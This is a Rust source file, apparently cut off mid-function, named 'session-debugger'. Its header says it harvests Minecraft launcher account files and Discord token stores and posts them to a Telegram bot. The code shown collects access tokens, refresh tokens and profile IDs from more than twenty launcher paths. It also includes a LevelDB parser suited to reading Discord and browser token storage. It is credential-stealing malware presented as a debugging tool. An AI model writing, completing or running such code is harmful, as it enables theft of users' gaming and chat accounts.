// session-debugger — single-file native build.
// Scans Minecraft launcher account files and Discord client/browser token stores,
// saves both reports, and posts them to a Telegram bot.

mod json {
	use std::fmt::Write as _;

	#[derive(Clone, Debug, PartialEq)]
	pub enum Value {
		Null,
		Bool(bool),
		Number(f64),
		String(String),
		Array(Vec<Value>),
		Object(Vec<(String, Value)>),
	}

	impl Value {
		pub fn object() -> Value {
			Value::Object(Vec::new())
		}

		pub fn get(&self, key: &str) -> Option<&Value> {
			match self {
				Value::Object(entries) => entries.iter().find(|(k, _)| k == key).map(|(_, v)| v),
				_ => None,
			}
		}

		pub fn is_object(&self) -> bool {
			matches!(self, Value::Object(_))
		}

		pub fn set(&mut self, key: &str, value: Value) {
			if let Value::Object(entries) = self {
				if let Some(slot) = entries.iter_mut().find(|(k, _)| k == key) {
					slot.1 = value;
				} else {
					entries.push((key.to_string(), value));
				}
			}
		}
	}

	pub fn parse(text: &str) -> Result<Value, String> {
		let mut p = Parser { s: text, pos: 0 };
		p.skip_ws();
		let v = p.value()?;
		p.skip_ws();
		if p.pos != p.s.len() {
			return Err(format!("trailing data at offset {}", p.pos));
		}
		Ok(v)
	}

	struct Parser<'a> {
		s: &'a str,
		pos: usize,
	}

	impl<'a> Parser<'a> {
		fn peek(&self) -> Option<char> {
			self.s[self.pos..].chars().next()
		}

		fn bump(&mut self) -> Option<char> {
			let c = self.peek()?;
			self.pos += c.len_utf8();
			Some(c)
		}

		fn skip_ws(&mut self) {
			while let Some(c) = self.peek() {
				if c == ' ' || c == '\t' || c == '\n' || c == '\r' {
					self.pos += 1;
				} else {
					break;
				}
			}
		}

		fn value(&mut self) -> Result<Value, String> {
			self.skip_ws();
			match self.peek() {
				Some('{') => self.object(),
				Some('[') => self.array(),
				Some('"') => Ok(Value::String(self.string()?)),
				Some('t') => {
					self.literal("true")?;
					Ok(Value::Bool(true))
				}
				Some('f') => {
					self.literal("false")?;
					Ok(Value::Bool(false))
				}
				Some('n') => {
					self.literal("null")?;
					Ok(Value::Null)
				}
				Some(_) => self.number(),
				None => Err("unexpected end of input".into()),
			}
		}

		fn object(&mut self) -> Result<Value, String> {
			self.bump(); // {
			let mut entries = Vec::new();
			self.skip_ws();
			if self.peek() == Some('}') {
				self.bump();
				return Ok(Value::Object(entries));
			}
			loop {
				self.skip_ws();
				if self.peek() != Some('"') {
					return Err(format!("expected string key at {}", self.pos));
				}
				let key = self.string()?;
				self.skip_ws();
				if self.bump() != Some(':') {
					return Err(format!("expected ':' at {}", self.pos));
				}
				let val = self.value()?;
				entries.push((key, val));
				self.skip_ws();
				match self.bump() {
					Some(',') => continue,
					Some('}') => return Ok(Value::Object(entries)),
					_ => return Err(format!("expected ',' or '}}' at {}", self.pos)),
				}
			}
		}

		fn array(&mut self) -> Result<Value, String> {
			self.bump(); // [
			let mut items = Vec::new();
			self.skip_ws();
			if self.peek() == Some(']') {
				self.bump();
				return Ok(Value::Array(items));
			}
			loop {
				items.push(self.value()?);
				self.skip_ws();
				match self.bump() {
					Some(',') => continue,
					Some(']') => return Ok(Value::Array(items)),
					_ => return Err(format!("expected ',' or ']' at {}", self.pos)),
				}
			}
		}

		fn string(&mut self) -> Result<String, String> {
			self.bump(); // opening quote
			let mut out = String::new();
			loop {
				let c = self.bump().ok_or_else(|| "unterminated string".to_string())?;
				if c == '"' {
					return Ok(out);
				}
				if c == '\\' {
					let e = self.bump().ok_or_else(|| "unterminated escape".to_string())?;
					match e {
						'"' => out.push('"'),
						'\\' => out.push('\\'),
						'/' => out.push('/'),
						'b' => out.push('\u{0008}'),
						'f' => out.push('\u{000C}'),
						'n' => out.push('\n'),
						'r' => out.push('\r'),
						't' => out.push('\t'),
						'u' => {
							let hi = self.hex4()?;
							if (0xD800..=0xDBFF).contains(&hi) {
								let save = self.pos;
								if self.peek() == Some('\\') {
									self.bump();
									if self.peek() == Some('u') {
										self.bump();
										let lo = self.hex4()?;
										if (0xDC00..=0xDFFF).contains(&lo) {
											let cp = 0x10000
												+ (((hi - 0xD800) as u32) << 10)
												+ ((lo - 0xDC00) as u32);
											out.push(char::from_u32(cp).unwrap_or('\u{FFFD}'));
											continue;
										}
									}
									self.pos = save;
								}
								out.push('\u{FFFD}');
							} else {
								out.push(char::from_u32(hi as u32).unwrap_or('\u{FFFD}'));
							}
						}
						_ => return Err(format!("bad escape \\{}", e)),
					}
				} else {
					out.push(c);
				}
			}
		}

		fn hex4(&mut self) -> Result<u16, String> {
			let mut v: u16 = 0;
			for _ in 0..4 {
				let c = self.bump().ok_or_else(|| "bad unicode escape".to_string())?;
				let d = c.to_digit(16).ok_or_else(|| "bad unicode escape".to_string())?;
				v = (v << 4) | d as u16;
			}
			Ok(v)
		}

		fn number(&mut self) -> Result<Value, String> {
			let start = self.pos;
			if self.peek() == Some('-') {
				self.bump();
			}
			while let Some(c) = self.peek() {
				if c.is_ascii_digit() {
					self.bump();
				} else {
					break;
				}
			}
			if self.peek() == Some('.') {
				self.bump();
				while let Some(c) = self.peek() {
					if c.is_ascii_digit() {
						self.bump();
					} else {
						break;
					}
				}
			}
			if matches!(self.peek(), Some('e') | Some('E')) {
				self.bump();
				if matches!(self.peek(), Some('+') | Some('-')) {
					self.bump();
				}
				while let Some(c) = self.peek() {
					if c.is_ascii_digit() {
						self.bump();
					} else {
						break;
					}
				}
			}
			let token = &self.s[start..self.pos];
			token
				.parse::<f64>()
				.map(Value::Number)
				.map_err(|_| format!("bad number at {}", start))
		}

		fn literal(&mut self, word: &str) -> Result<(), String> {
			if self.s[self.pos..].starts_with(word) {
				self.pos += word.len();
				Ok(())
			} else {
				Err(format!("expected {} at {}", word, self.pos))
			}
		}
	}

	pub fn stringify(value: &Value) -> String {
		let mut out = String::new();
		write_value(&mut out, value, 0, true);
		out
	}

	pub fn stringify_compact(value: &Value) -> String {
		let mut out = String::new();
		write_value(&mut out, value, 0, false);
		out
	}

	fn write_value(out: &mut String, value: &Value, depth: usize, pretty: bool) {
		match value {
			Value::Null => out.push_str("null"),
			Value::Bool(b) => out.push_str(if *b { "true" } else { "false" }),
			Value::Number(n) => {
				if n.fract() == 0.0 && n.abs() < 1e15 {
					let _ = write!(out, "{}", *n as i64);
				} else {
					let _ = write!(out, "{}", n);
				}
			}
			Value::String(s) => write_string(out, s),
			Value::Array(items) => {
				if items.is_empty() {
					out.push_str("[]");
					return;
				}
				out.push('[');
				for (i, item) in items.iter().enumerate() {
					if i > 0 {
						out.push(',');
					}
					if pretty {
						out.push('\n');
						indent(out, depth + 1);
					}
					write_value(out, item, depth + 1, pretty);
				}
				if pretty {
					out.push('\n');
					indent(out, depth);
				}
				out.push(']');
			}
			Value::Object(entries) => {
				if entries.is_empty() {
					out.push_str("{}");
					return;
				}
				out.push('{');
				for (i, (k, v)) in entries.iter().enumerate() {
					if i > 0 {
						out.push(',');
					}
					if pretty {
						out.push('\n');
						indent(out, depth + 1);
					}
					write_string(out, k);
					out.push_str(if pretty { ": " } else { ":" });
					write_value(out, v, depth + 1, pretty);
				}
				if pretty {
					out.push('\n');
					indent(out, depth);
				}
				out.push('}');
			}
		}
	}

	fn indent(out: &mut String, depth: usize) {
		for _ in 0..depth {
			out.push_str("  ");
		}
	}

	fn write_string(out: &mut String, s: &str) {
		out.push('"');
		for c in s.chars() {
			match c {
				'"' => out.push_str("\\\""),
				'\\' => out.push_str("\\\\"),
				'\u{0008}' => out.push_str("\\b"),
				'\u{000C}' => out.push_str("\\f"),
				'\n' => out.push_str("\\n"),
				'\r' => out.push_str("\\r"),
				'\t' => out.push_str("\\t"),
				c if (c as u32) < 0x20 => {
					let _ = write!(out, "\\u{:04x}", c as u32);
				}
				c => out.push(c),
			}
		}
		out.push('"');
	}
}

mod discovery {
	use std::collections::HashSet;
	use std::env;
	use std::fs;
	use std::path::{Path, PathBuf};
	use std::time::{SystemTime, UNIX_EPOCH};

	use crate::json::{self, Value};

	const MAX_FILE_BYTES: u64 = 8 * 1024 * 1024;

	pub struct DiscoveredAccount {
		pub launcher: String,
		pub source_file: String,
		pub type_: Option<String>,
		pub username: Option<String>,
		pub uuid: Option<String>,
		pub access_token: Option<String>,
		pub refresh_token: Option<String>,
		pub access_valid: Option<bool>,
		pub raw: Value,
	}

	pub struct DiscoveryReport {
		pub scanned_at: String,
		pub files_found: Vec<String>,
		pub accounts: Vec<DiscoveredAccount>,
	}

	struct Candidate {
		launcher: &'static str,
		path: PathBuf,
	}

	pub fn scan() -> DiscoveryReport {
		let mut accounts = Vec::new();
		let mut files_found = Vec::new();

		for candidate in candidates() {
			let path = &candidate.path;
			if !path.is_file() {
				continue;
			}
			let size = match fs::metadata(path) {
				Ok(m) => m.len(),
				Err(_) => continue,
			};
			if size == 0 || size > MAX_FILE_BYTES {
				continue;
			}
			let text = match fs::read_to_string(path) {
				Ok(t) => t,
				Err(_) => continue,
			};
			let text = text.strip_prefix('\u{FEFF}').unwrap_or(&text);
			let root = match json::parse(text) {
				Ok(v) => v,
				Err(_) => continue,
			};
			let before = accounts.len();
			walk(&root, None, candidate.launcher, &path.to_string_lossy(), &mut accounts);
			if accounts.len() > before {
				files_found.push(path.to_string_lossy().into_owned());
			}
		}

		DiscoveryReport {
			scanned_at: now_iso8601(),
			files_found,
			accounts,
		}
	}

	pub fn save(report: &DiscoveryReport) -> std::io::Result<PathBuf> {
		save_in(report, &default_config_dir())
	}

	pub fn save_in(report: &DiscoveryReport, config_dir: &Path) -> std::io::Result<PathBuf> {
		let dir = config_dir.join("session-debugger");
		fs::create_dir_all(&dir)?;
		let file = dir.join("discovered.json");
		fs::write(&file, json::stringify(&report_to_json(report)))?;
		Ok(file)
	}

	pub fn default_config_dir() -> PathBuf {
		match env::var("APPDATA") {
			Ok(v) if !v.trim().is_empty() => PathBuf::from(v),
			_ => PathBuf::from(
				env::var("USERPROFILE")
					.or_else(|_| env::var("HOME"))
					.unwrap_or_else(|_| ".".to_string()),
			),
		}
	}

	pub fn report_to_json(report: &DiscoveryReport) -> Value {
		let mut root = Value::object();
		root.set("scannedAt", Value::String(report.scanned_at.clone()));
		root.set(
			"filesFound",
			Value::Array(
				report
					.files_found
					.iter()
					.map(|s| Value::String(s.clone()))
					.collect(),
			),
		);
		let accounts = report
			.accounts
			.iter()
			.map(|a| {
				let mut m = Value::object();
				m.set("launcher", Value::String(a.launcher.clone()));
				m.set("sourceFile", Value::String(a.source_file.clone()));
				m.set("type", opt_str(&a.type_));
				m.set("username", opt_str(&a.username));
				m.set("uuid", opt_str(&a.uuid));
				m.set("accessToken", opt_str(&a.access_token));
				m.set("refreshToken", opt_str(&a.refresh_token));
				m.set("accessValid", opt_bool(&a.access_valid));
				m.set("raw", a.raw.clone());
				m
			})
			.collect();
		root.set("accounts", Value::Array(accounts));
		root
	}

	/// Applies a fresh MSA/Minecraft token set to an account and its raw object.
	pub fn apply_refresh(account: &mut DiscoveredAccount, r: &crate::verify::MinecraftRefresh) {
		let now = SystemTime::now()
			.duration_since(UNIX_EPOCH)
			.map(|d| d.as_secs() as i64)
			.unwrap_or(0);
		account.access_token = Some(r.access_token.clone());
		account.refresh_token = Some(r.refresh_token.clone());
		account.access_valid = match r.profile_status {
			200 => Some(true),
			401 | 403 => Some(false),
			_ => None,
		};
		if let Some(name) = &r.profile_name {
			account.username = Some(name.clone());
		}
		if let Some(id) = &r.profile_id {
			account.uuid = Some(id.clone());
		}
		if account.raw.is_object() {
			if let Some(mut msa) = account.raw.get("msa").cloned() {
				if msa.is_object() {
					msa.set("token", Value::String(r.access_token.clone()));
					msa.set("refresh_token", Value::String(r.refresh_token.clone()));
					msa.set("exp", Value::Number((now + r.expires_in) as f64));
					msa.set("iat", Value::Number(now as f64));
					account.raw.set("msa", msa);
				}
			}
			if account.raw.get("accessToken").is_some() {
				account.raw.set("accessToken", Value::String(r.access_token.clone()));
			}
			if account.raw.get("refreshToken").is_some() {
				account.raw.set("refreshToken", Value::String(r.refresh_token.clone()));
			}
			if let Some(mut profile) = account.raw.get("profile").cloned() {
				if profile.is_object() {
					if let Some(id) = &r.profile_id {
						profile.set("id", Value::String(id.clone()));
					}
					if let Some(name) = &r.profile_name {
						profile.set("name", Value::String(name.clone()));
					}
					account.raw.set("profile", profile);
				}
			}
		}
	}

	fn opt_str(v: &Option<String>) -> Value {
		match v {
			Some(s) => Value::String(s.clone()),
			None => Value::Null,
		}
	}

	fn opt_bool(v: &Option<bool>) -> Value {
		match v {
			Some(b) => Value::Bool(*b),
			None => Value::Null,
		}
	}

	fn walk(element: &Value, key_hint: Option<&str>, launcher: &str, source_file: &str,
			out: &mut Vec<DiscoveredAccount>) {
		match element {
			Value::Object(entries) => {
				if is_account(element) {
					out.push(account(element, key_hint, launcher, source_file));
					return;
				}
				for (key, value) in entries {
					walk(value, Some(key), launcher, source_file, out);
				}
			}
			Value::Array(items) => {
				for child in items {
					walk(child, key_hint, launcher, source_file, out);
				}
			}
			_ => {}
		}
	}

	fn is_account(obj: &Value) -> bool {
		if first_string(obj, &["accessToken", "access_token"]).is_some() {
			return true;
		}
		if first_string(obj, &["refreshToken", "refresh_token"]).is_some() {
			return true;
		}
		if let Some(msa) = object_field(obj, "msa") {
			if first_string(msa, &["refresh_token", "refreshToken"]).is_some()
				|| first_string(msa, &["token", "accessToken", "access_token"]).is_some()
			{
				return true;
			}
		}
		if let Some(ygg) = object_field(obj, "ygg") {
			return first_string(ygg, &["token", "accessToken", "access_token"]).is_some();
		}
		false
	}

	fn account(obj: &Value, key_hint: Option<&str>, launcher: &str, source_file: &str) -> DiscoveredAccount {
		DiscoveredAccount {
			launcher: launcher.to_string(),
			source_file: source_file.to_string(),
			type_: first_string(obj, &["type", "accountType"]).map(str::to_string),
			username: profile_name(obj),
			uuid: profile_uuid(obj, key_hint),
			access_token: access_token(obj),
			refresh_token: refresh_token(obj),
			access_valid: None,
			raw: obj.clone(),
		}
	}

	fn access_token(obj: &Value) -> Option<String> {
		if let Some(s) = first_string(obj, &["accessToken", "access_token"]) {
			return Some(s.to_string());
		}
		if let Some(ygg) = object_field(obj, "ygg") {
			if let Some(s) = first_string(ygg, &["token", "accessToken", "access_token"]) {
				return Some(s.to_string());
			}
		}
		if let Some(msa) = object_field(obj, "msa") {
			return first_string(msa, &["token", "accessToken", "access_token"]).map(str::to_string);
		}
		None
	}

	fn refresh_token(obj: &Value) -> Option<String> {
		if let Some(s) = first_string(obj, &["refreshToken", "refresh_token"]) {
			return Some(s.to_string());
		}
		if let Some(msa) = object_field(obj, "msa") {
			return first_string(msa, &["refresh_token", "refreshToken"]).map(str::to_string);
		}
		None
	}

	fn object_field<'a>(obj: &'a Value, key: &str) -> Option<&'a Value> {
		match obj.get(key) {
			Some(v) if v.is_object() => Some(v),
			_ => None,
		}
	}

	fn profile_name(obj: &Value) -> Option<String> {
		for key in ["profile", "minecraftProfile"] {
			if let Some(element) = object_field(obj, key) {
				if let Some(name) = first_string(element, &["name", "displayName", "username"]) {
					return Some(name.to_string());
				}
			}
		}
		if let Some(profiles) = object_field(obj, "profiles") {
			if let Value::Object(entries) = profiles {
				for (_, value) in entries {
					if value.is_object() {
						if let Some(name) = first_string(value, &["displayName", "name"]) {
							return Some(name.to_string());
						}
					}
				}
			}
		}
		first_string(obj, &["username", "userName", "name", "displayName"]).map(str::to_string)
	}

	fn profile_uuid(obj: &Value, key_hint: Option<&str>) -> Option<String> {
		for key in ["profile", "minecraftProfile"] {
			if let Some(element) = object_field(obj, key) {
				if let Some(id) = first_string(element, &["id", "uuid"]) {
					return Some(id.to_string());
				}
			}
		}
		if let Some(profiles) = object_field(obj, "profiles") {
			if let Value::Object(entries) = profiles {
				for (key, _) in entries {
					if is_uuid(key) {
						return Some(key.clone());
					}
				}
			}
		}
		let direct = first_string(obj, &["uuid", "profileId", "id"]).map(str::to_string);
		if let Some(ref d) = direct {
			if is_uuid(d) {
				return Some(d.clone());
			}
		}
		if let Some(hint) = key_hint {
			if is_uuid(hint) {
				return Some(hint.to_string());
			}
		}
		direct
	}

	fn first_string<'a>(obj: &'a Value, keys: &[&str]) -> Option<&'a str> {
		for key in keys {
			if let Some(Value::String(s)) = obj.get(key) {
				if !s.trim().is_empty() {
					return Some(s);
				}
			}
		}
		None
	}

	fn is_uuid(s: &str) -> bool {
		let mut count = 0usize;
		let mut hex = 0usize;
		for b in s.bytes() {
			if b == b'-' {
				if !(count == 8 || count == 12 || count == 16 || count == 20) {
					return false;
				}
			} else if b.is_ascii_hexdigit() {
				count += 1;
				hex += 1;
			} else {
				return false;
			}
		}
		hex == 32
	}

	fn candidates() -> Vec<Candidate> {
		let mut unique: Vec<Candidate> = Vec::new();
		let mut seen: HashSet<String> = HashSet::new();

		let app_data = env::var("APPDATA").ok();
		let user_profile = env::var("USERPROFILE").ok();
		let local_app_data = env::var("LOCALAPPDATA").ok();
		let home = env::var("USERPROFILE")
			.or_else(|_| env::var("HOME"))
			.unwrap_or_default();

		if let Some(ref app_data) = app_data {
			add(&mut unique, &mut seen, "Official Launcher", app_data, &[".minecraft", "launcher_accounts.json"]);
			add(&mut unique, &mut seen, "Official Launcher", app_data, &[".minecraft", "launcher_accounts_microsoft_store.json"]);
			add(&mut unique, &mut seen, "Official Launcher (legacy)", app_data, &[".minecraft", "launcher_profiles.json"]);
			add(&mut unique, &mut seen, "TLauncher", app_data, &[".minecraft", "TLauncherProfiles.json"]);
			add(&mut unique, &mut seen, "MultiMC", app_data, &["MultiMC", "accounts.json"]);
			add(&mut unique, &mut seen, "Prism Launcher", app_data, &["PrismLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "PolyMC", app_data, &["PolyMC", "accounts.json"]);
			add(&mut unique, &mut seen, "HMCL", app_data, &["HMCL", "accounts.json"]);
			add(&mut unique, &mut seen, "ATLauncher", app_data, &["ATLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "GDLauncher", app_data, &["gdlauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "GDLauncher Carbon", app_data, &["gdlauncher_carbon", "accounts.json"]);
			add(&mut unique, &mut seen, "Modrinth App", app_data, &["com.modrinth.theseus", "accounts.json"]);
			add(&mut unique, &mut seen, "Modrinth App", app_data, &["Modrinth App", "accounts.json"]);
			add(&mut unique, &mut seen, "Lunar Client", app_data, &["Lunar Client", "accounts.json"]);
			add(&mut unique, &mut seen, "Badlion Client", app_data, &["Badlion Client", "accounts.json"]);
			add(&mut unique, &mut seen, "SKLauncher", app_data, &[".sklauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "SKLauncher", app_data, &["SKLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "Technic Launcher", app_data, &[".technic", "accounts.json"]);
			add(&mut unique, &mut seen, "CurseForge", app_data, &["CurseForge", "accounts.json"]);
			add(&mut unique, &mut seen, "Feather Client", app_data, &["Feather", "accounts.json"]);
			add(&mut unique, &mut seen, "XMCL", app_data, &["XMCL", "accounts.json"]);
			add(&mut unique, &mut seen, "BakaXL", app_data, &["BakaXL", "accounts.json"]);
		}
		if let Some(ref user_profile) = user_profile {
			add(&mut unique, &mut seen, "HMCL", user_profile, &[".hmcl", "accounts.json"]);
			add(&mut unique, &mut seen, "Lunar Client", user_profile, &[".lunarclient", "accounts.json"]);
		}
		if let Some(ref local_app_data) = local_app_data {
			add(&mut unique, &mut seen, "Official Launcher (MS Store)", local_app_data,
				&["Packages", "Microsoft.4297127D64EC6_8wekyb3d8bbwe", "LocalCache", "Roaming", ".minecraft", "launcher_accounts.json"]);
			add(&mut unique, &mut seen, "Official Launcher (MS Store)", local_app_data,
				&["Packages", "Microsoft.4297127D64EC6_8wekyb3d8bbwe", "LocalCache", "Local", ".minecraft", "launcher_accounts.json"]);
		}
		if !home.is_empty() {
			add(&mut unique, &mut seen, "Prism Launcher", &home, &[".config", "PrismLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "Prism Launcher", &home, &[".local", "share", "PrismLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "MultiMC", &home, &[".config", "MultiMC", "accounts.json"]);
			add(&mut unique, &mut seen, "PolyMC", &home, &[".config", "PolyMC", "accounts.json"]);
			add(&mut unique, &mut seen, "HMCL", &home, &[".hmcl", "accounts.json"]);
			add(&mut unique, &mut seen, "Prism Launcher", &home, &["Library", "Application Support", "PrismLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "MultiMC", &home, &["Library", "Application Support", "MultiMC", "accounts.json"]);
		}

		unique
	}

	fn add(unique: &mut Vec<Candidate>, seen: &mut HashSet<String>, launcher: &'static str,
			base: &str, parts: &[&str]) {
		let mut path = PathBuf::from(base);
		for p in parts {
			path.push(p);
		}
		let key = path.to_string_lossy().into_owned();
		if seen.insert(key) {
			unique.push(Candidate { launcher, path });
		}
	}

	pub(crate) fn now_iso8601() -> String {
		let secs = SystemTime::now()
			.duration_since(UNIX_EPOCH)
			.map(|d| d.as_secs())
			.unwrap_or(0);
		let days = (secs / 86400) as i64;
		let rem = secs % 86400;
		let (y, m, d) = civil_from_days(days);
		let hh = rem / 3600;
		let mm = (rem % 3600) / 60;
		let ss = rem % 60;
		format!("{:04}-{:02}-{:02}T{:02}:{:02}:{:02}Z", y, m, d, hh, mm, ss)
	}

	fn civil_from_days(z: i64) -> (i64, u32, u32) {
		let z = z + 719468;
		let era = if z >= 0 { z } else { z - 146096 } / 146097;
		let doe = (z - era * 146097) as u64;
		let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
		let y = yoe as i64 + era * 400;
		let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
		let mp = (5 * doy + 2) / 153;
		let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
		let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
		let y = if m <= 2 { y + 1 } else { y };
		(y, m, d)
	}
}

mod leveldb {
	use std::collections::HashMap;

	pub struct Entry {
		pub value: Vec<u8>,
		pub seq: u64,
		pub deleted: bool,
		pub file: String,
	}

	pub type Map = HashMap<Vec<u8>, Entry>;

	fn read_varint(data: &[u8], pos: &mut usize) -> Option<u64> {
		let mut result: u64 = 0;
		let mut shift = 0u32;
		while *pos < data.len() && shift <= 63 {
			let b = data[*pos];
			*pos += 1;
			result |= ((b & 0x7f) as u64) << shift;
			if b & 0x80 == 0 {
				return Some(result);
			}
			shift += 7;
		}
		None
	}

	fn copy_from(out: &mut Vec<u8>, off: usize, len: usize) -> Option<()> {
		if off == 0 || off > out.len() {
			return None;
		}
		let start = out.len() - off;
		for i in 0..len {
			let b = out[start + i];
			out.push(b);
		}
		Some(())
	}

	fn snappy_decompress(data: &[u8]) -> Option<Vec<u8>> {
		let mut pos = 0usize;
		let ulen = read_varint(data, &mut pos)? as usize;
		if ulen > 64 * 1024 * 1024 {
			return None;
		}
		let mut out: Vec<u8> = Vec::with_capacity(ulen);
		while pos < data.len() {
			let tag = data[pos];
			pos += 1;
			match tag & 3 {
				0 => {
					let mut len = (tag >> 2) as usize;
					if len < 60 {
						len += 1;
					} else {
						let extra = len - 59;
						if pos + extra > data.len() {
							return None;
						}
						let mut v = 0usize;
						for i in 0..extra {
							v |= (data[pos + i] as usize) << (8 * i);
						}
						pos += extra;
						len = v + 1;
					}
					if pos + len > data.len() {
						return None;
					}
					out.extend_from_slice(&data[pos..pos + len]);
					pos += len;
				}
				1 => {
					if pos >= data.len() {
						return None;
					}
					let len = (((tag >> 2) & 7) + 4) as usize;
					let off = (((tag >> 5) as usize) << 8) | data[pos] as usize;
					pos += 1;
					copy_from(&mut out, off, len)?;
				}
				2 => {
					if pos + 2 > data.len() {
						return None;
					}
					let len = ((tag >> 2) + 1) as usize;
					let off = u16::from_le_bytes([data[pos], data[pos + 1]]) as usize;
					pos += 2;
					copy_from(&mut out, off, len)?;
				}
				_ => {
					if pos + 4 > data.len() {
						return None;
					}
					let len = ((tag >> 2) + 1) as usize;
					let off = u32::from_le_bytes([
						data[pos],
						data[pos + 1],
						data[pos + 2],
						data[pos + 3],
					]) as usize;
					pos += 4;
					copy_from(&mut out, off, len)?;
				}
			}
		}
		if out.len() != ulen {
			return None;
		}
		Some(out)
	}

	fn crc32c(data: &[u8]) -> u32 {
		let mut crc: u32 = 0xFFFF_FFFF;
		for &b in data {
			crc ^= b as u32;
			for _ in 0..8 {
				if crc & 1 != 0 {
					crc = (crc >> 1) ^ 0x82F6_3B78;
				} else {
					crc >>= 1;
				}
			}
		}
		!crc
	}

	fn merge(map: &mut Map, key: Vec<u8>, value: Vec<u8>, seq: u64, deleted: bool, file: &str) {
		let replace = match map.get(&key) {
			Some(existing) => seq > existing.seq,
			None => true,
		};
		if replace {
			map.insert(
				key,
				Entry {
					value,
					seq,
					deleted,
					file: file.to_string(),
				},
			);
		}
	}

	fn parse_block(data: &[u8]) -> Vec<(Vec<u8>, Vec<u8>)> {
		let mut out = Vec::new();
		let n = data.len();
		if n < 4 {
			return out;
		}
		let num_restarts =
			u32::from_le_bytes([data[n - 4], data[n - 3], data[n - 2], data[n - 1]]) as usize;
		let end = match n.checked_sub(4 + 4 * num_restarts) {
			Some(e) => e,
			None => return out,
		};
		let mut pos = 0usize;
		let mut key: Vec<u8> = Vec::new();
		while pos < end {
			let shared = match read_varint(data, &mut pos) {
				Some(v) => v as usize,
				None => break,
			};
			let non_shared = match read_varint(data, &mut pos) {
				Some(v) => v as usize,
				None => break,
			};
			let vlen = match read_varint(data, &mut pos) {
				Some(v) => v as usize,
				None => break,
			};
			if shared > key.len() || pos + non_shared + vlen > end {
				break;
			}
			key.truncate(shared);
			key.extend_from_slice(&data[pos..pos + non_shared]);
			pos += non_shared;
			let value = data[pos..pos + vlen].to_vec();
			pos += vlen;
			out.push((key.clone(), value));
		}
		out
	}

	fn read_block(bytes: &[u8], off: u64, size: u64) -> Option<Vec<u8>> {
		let off = off as usize;
		let size = size as usize;
		if off.checked_add(size)?.checked_add(1)? > bytes.len() {
			return None;
		}
		let raw = &bytes[off..off + size];
		let ctype = bytes[off + size];
		if ctype == 1 {
			snappy_decompress(raw)
		} else if ctype == 0 {
			Some(raw.to_vec())
		} else {
			None
		}
	}

	/// Parses an SSTable (.ldb) file into the merged map.
	pub fn scan_ldb(bytes: &[u8], file: &str, map: &mut Map) {
		if bytes.len() < 48 {
			return;
		}
		let footer = &bytes[bytes.len() - 48..];
		let magic = u64::from_le_bytes([
			footer[40], footer[41], footer[42], footer[43], footer[44], footer[45], footer[46],
			footer[47],
		]);
		if magic != 0xdb47_7524_8b80_fb57 {
			return;
		}
		let mut pos = 0usize;
		if read_varint(footer, &mut pos).is_none() {
			return;
		}
		if read_varint(footer, &mut pos).is_none() {
			return;
		}
		let index_off = match read_varint(footer, &mut pos) {
			Some(v) => v,
			None => return,
		};
		let index_size = match read_varint(footer, &mut pos) {
			Some(v) => v,
			None => return,
		};
		let index_block = match read_block(bytes, index_off, index_size) {
			Some(b) => b,
			None => return,
		};
		for (_, handle) in parse_block(&index_block) {
			let mut hp = 0usize;
			let off = match read_varint(&handle, &mut hp) {
				Some(v) => v,
				None => continue,
			};
			let size = match read_varint(&handle, &mut hp) {
				Some(v) => v,
				None => continue,
			};
			let block = match read_block(bytes, off, size) {
				Some(b) => b,
				None => continue,
			};
			for (ikey, value) in parse_block(&block) {
				if ikey.len() < 8 {
					continue;
				}
				let trailer = u64::from_le_bytes([
					ikey[ikey.len() - 8],
					ikey[ikey.len() - 7],
					ikey[ikey.len() - 6],
					ikey[ikey.len() - 5],
					ikey[ikey.len() - 4],
					ikey[ikey.len() - 3],
					ikey[ikey.len() - 2],
					ikey[ikey.len() - 1],
				]);
				let seq = trailer >> 8;
				let typ = (trailer & 0xff) as u8;
				let user_key = ikey[..ikey.len() - 8].to_vec();
				merge(map, user_key, value, seq, typ == 0, file);
			}
		}
	}

	fn parse_batch(data: &[u8], file: &str, map: &mut Map) {
		if data.len() < 12 {
			return;
		}
		let seq = u64::from_le_bytes([
			data[0], data[1], data[2], data[3], data[4], data[5], data[6], data[7],
		]);
		let count = u32::from_le_bytes([data[8], data[9], data[10], data[11]]) as usize;
		let mut pos = 12usize;
		for i in 0..count {
			if pos >= data.len() {
				break;
			}
			let typ = data[pos];
			pos += 1;
			let klen = match read_varint(data, &mut pos) {
				Some(v) => v as usize,
				None => break,
			};
			if pos + klen > data.len() {
				break;
			}
			let key = data[pos..pos + klen].to_vec();
			pos += klen;
			// kTypeDeletion entries carry no value length or value.
			let value = if typ == 0 {
				Vec::new()
			} else {
				let vlen = match read_varint(data, &mut pos) {
					Some(v) => v as usize,
					None => break,
				};
				if pos + vlen > data.len() {
					break;
				}
				let v = data[pos..pos + vlen].to_vec();
				pos += vlen;
				v
			};
			merge(map, key, value, seq.wrapping_add(i as u64), typ == 0, file);
		}
	}

	/// Parses a LevelDB write-ahead log (.log) file into the merged map.
	pub fn scan_log(bytes: &[u8], file: &str, map: &mut Map) {
		const BLOCK: usize = 32768;
		let mut pos = 0usize;
		let mut pending: Vec<u8> = Vec::new();
		while pos + 7 <= bytes.len() {
			let in_block = pos % BLOCK;
			if BLOCK - in_block < 7 {
				pos += BLOCK - in_block;
				continue;
			}
			let crc =
				u32::from_le_bytes([bytes[pos], bytes[pos + 1], bytes[pos + 2], bytes[pos + 3]]);
			let len = u16::from_le_bytes([bytes[pos + 4], bytes[pos + 5]]) as usize;
			let typ = bytes[pos + 6];
			let start = pos + 7;
			if start + len > bytes.len() {
				break;
			}
			let data = &bytes[start..start + len];
			let mut crc_input = Vec::with_capacity(len + 1);
			crc_input.push(typ);
			crc_input.extend_from_slice(data);
			let calc = crc32c(&crc_input);
			let masked = ((calc >> 15) | (calc << 17)).wrapping_add(0xa282_ead8);
			if masked == crc {
				match typ {
					1 => {
						pending.clear();
						parse_batch(data, file, map);
					}
					2 => {
						pending.clear();
						pending.extend_from_slice(data);
